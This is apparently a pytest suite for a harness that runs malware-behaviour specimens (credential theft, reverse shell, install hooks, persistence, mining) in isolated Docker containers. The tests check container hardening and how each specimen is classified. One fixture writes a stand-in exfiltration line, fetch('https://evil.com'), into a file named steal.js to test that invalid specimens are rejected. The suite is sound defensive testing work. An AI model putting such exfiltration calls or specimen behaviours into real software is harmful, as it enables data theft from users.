from __future__ import annotations

import json
import os
import shutil
import subprocess
from collections.abc import Sequence
from pathlib import Path
from typing import Any

import pytest

from zoo.selfcheck import Docker, SelfCheck, selfcheck_tree, to_json, write_results
from zoo.validate import validate_tree

SPECIMENS = Path(__file__).resolve().parent / "specimens"


class FakeDocker:
    """Answers docker commands; `entry`/`check` script the specimen and selfcheck.sh runs."""

    def __init__(
        self,
        *,
        entry_exit: int = 0,
        check_exit: int = 0,
        hits: Sequence[dict[str, Any]] = (),
        fail: str | None = None,
        timeout_on: str | None = None,
    ) -> None:
        self.calls: list[list[str]] = []
        self.entry_exit, self.check_exit = entry_exit, check_exit
        self.hits, self.fail, self.timeout_on = hits, fail, timeout_on

    def __call__(self, args: Sequence[str], timeout: float | None) -> subprocess.CompletedProcess[str]:
        args = list(args)
        self.calls.append(args)
        sub = args[1]
        ok = subprocess.CompletedProcess(args, 0, "", "")
        if sub == self.fail:
            return subprocess.CompletedProcess(args, 1, "", f"{sub} failed")
        if sub == "logs":
            return subprocess.CompletedProcess(args, 0, "", '{"ready": true}\n')
        if sub == "run" and "--rm" in args:
            name = args[args.index("--name") + 1]
            if self.timeout_on and name.endswith(self.timeout_on):
                raise subprocess.TimeoutExpired(args, timeout or 0)
            if name.endswith("-entry"):
                log = Path(next(a for a in args if a.endswith(":/zoo/log:ro")).split(":")[0]) / "hits.jsonl"
                with log.open("a") as f:
                    for h in self.hits:
                        f.write(json.dumps(h) + "\n")
                return subprocess.CompletedProcess(args, self.entry_exit, "entry out\n", "")
            return subprocess.CompletedProcess(args, self.check_exit, "check out\n", "")
        return ok

    def subcommands(self) -> list[str]:
        return [" ".join(c[1:3]) for c in self.calls]


def check_one(specimen: str, fake: FakeDocker) -> Any:
    (result,) = [r for r in validate_tree(SPECIMENS) if r.path.name == specimen]
    return SelfCheck(Docker(runner=fake), uid=1000, gid=1000).check(result)


def dns(name: str, reserved: bool) -> dict[str, Any]:
    return {"sink": "dns", "event": "query", "qname": name, "reserved": reserved}


def test_confirmed_and_hardened() -> None:
    fake = FakeDocker(hits=[dns("paste.zoo.test", True)])
    out = check_one("zoo-aws-paste", fake)
    assert (out.status, out.reasons, out.hits, out.entry_exit, out.check_exit) == ("confirmed", [], 1, 0, 0)
    net = next(c for c in fake.calls if c[1:3] == ["network", "create"])
    assert "--internal" in net and "172.31.250.0/24" in net
    sink = next(c for c in fake.calls if c[1] == "run" and "-d" in c)
    entry = next(c for c in fake.calls if c[1] == "run" and c[c.index("--name") + 1].endswith("-entry"))
    for run in (sink, entry):
        for flag in ("--read-only", "no-new-privileges", "ALL", "1000:1000", "--pids-limit", "--memory"):
            assert flag in run, (flag, run)
    assert sink[sink.index("--ip") + 1] == "172.31.250.2"
    assert any(a.endswith(":/etc/resolv.conf:ro") for a in entry)
    assert "ZOO_FAKE_AWS_KEY=AKIAZOOSELFCHECK0001" in entry and "NPM_CONFIG_OFFLINE=true" in entry
    assert entry[-4:] == ["alpine:3.22", "sh", "-c", "sh steal.sh"]
    assert fake.subcommands()[-2:] == ["rm -f", "network rm"]  # cleaned up


def test_selfcheck_failure_is_broken() -> None:
    out = check_one("zoo-broken-dns", FakeDocker(check_exit=1))
    assert out.status == "broken" and out.reasons == ["selfcheck.sh exited 1: the behaviour was not seen"]


def test_real_name_is_broken_even_if_selfcheck_passes() -> None:
    out = check_one("zoo-real-name", FakeDocker(hits=[dns("github.com", False), dns("paste.zoo.test", True)]))
    assert out.status == "broken"
    assert out.reasons == ["looked up real names (safety rule 2): github.com"]


def test_entry_timeout_is_a_note() -> None:
    fake = FakeDocker(timeout_on="-entry")
    out = check_one("zoo-stratum", fake)
    assert out.status == "confirmed" and out.entry_timed_out
    assert "ran past its timeout" in out.reasons[0]
    assert ["rm", "-f"] in [c[1:3] for c in fake.calls]


def test_selfcheck_timeout_is_broken() -> None:
    out = check_one("zoo-stratum", FakeDocker(timeout_on="-check"))
    assert out.status == "broken" and out.check_exit is None


@pytest.mark.parametrize("fail", ["network", "pull"])
def test_docker_failure_is_an_error_and_cleans_up(fail: str) -> None:
    fake = FakeDocker(fail=fail)
    out = check_one("zoo-aws-paste", fake)
    assert out.status == "error" and f"docker {fail}" in out.reasons[0]
    if fail == "pull":
        assert fake.subcommands()[-2:] == ["rm -f", "network rm"]


def test_sink_that_never_gets_ready() -> None:
    class Dead(FakeDocker):
        def __call__(self, args: Sequence[str], timeout: float | None) -> subprocess.CompletedProcess[str]:
            if args[1] == "logs":
                return subprocess.CompletedProcess(list(args), 0, "", "Traceback: boom")
            if args[1] == "inspect":
                return subprocess.CompletedProcess(list(args), 0, "false\n", "")
            return super().__call__(args, timeout)

    out = check_one("zoo-aws-paste", Dead())
    assert out.status == "error" and "sink container stopped" in out.reasons[0]


def test_invalid_specimens_are_not_run(make_specimen: Any, tmp_path: Path) -> None:
    make_specimen(files={"payload/steal.js": "fetch('https://evil.com')\n"})
    fake = FakeDocker()
    (out,) = selfcheck_tree([tmp_path / "specimens"], SelfCheck(Docker(runner=fake)))
    assert out.status == "invalid" and "evil.com" in out.reasons[0]
    assert fake.calls == []


def test_only_and_results_file(tmp_path: Path) -> None:
    checker = SelfCheck(Docker(runner=FakeDocker()), uid=1000, gid=1000)
    outs = selfcheck_tree([SPECIMENS], checker, only=["zoo-bashrc", "resource-abuse/zoo-stratum"])
    assert [o.specimen for o in outs] == ["persistence/zoo-bashrc", "resource-abuse/zoo-stratum"]
    write_results(outs, tmp_path / "r" / "selfcheck.json")
    data = json.loads((tmp_path / "r" / "selfcheck.json").read_text())
    assert data["counts"] == {"confirmed": 2} and to_json(outs)["specimens"][0]["status"] == "confirmed"


def test_test_specimens_are_valid() -> None:
    results = validate_tree(SPECIMENS)
    assert len(results) == 7 and all(r.ok for r in results), [str(i) for r in results for i in r.issues]


EXPECTED = {
    "credential-theft/zoo-aws-paste": "confirmed",
    "exfiltration/zoo-broken-dns": "broken",
    "exfiltration/zoo-real-name": "broken",
    "exfiltration/zoo-revshell": "confirmed",
    "install-hook/zoo-npm-postinstall": "confirmed",
    "persistence/zoo-bashrc": "confirmed",
    "resource-abuse/zoo-stratum": "confirmed",
}


@pytest.mark.skipif(
    not os.environ.get("ZOO_ITEST") or shutil.which("docker") is None, reason="set ZOO_ITEST=1 (needs Docker)"
)
def test_itest_real_docker() -> None:
    outs = selfcheck_tree([SPECIMENS], SelfCheck(Docker()))
    got = {o.specimen: o.status for o in outs}
    assert got == EXPECTED, [(o.specimen, o.status, o.reasons, o.entry_output, o.check_output) for o in outs]
    real = next(o for o in outs if o.specimen == "exfiltration/zoo-real-name")
    assert real.reasons == ["looked up real names (safety rule 2): github.com"]
    left = subprocess.run(["docker", "ps", "-aq", "--filter", "name=zoo-"], capture_output=True, text=True, check=True)
    nets = subprocess.run(
        ["docker", "network", "ls", "-q", "--filter", "name=zoo-"], capture_output=True, text=True, check=True
    )
    assert left.stdout.strip() == "" and nets.stdout.strip() == ""
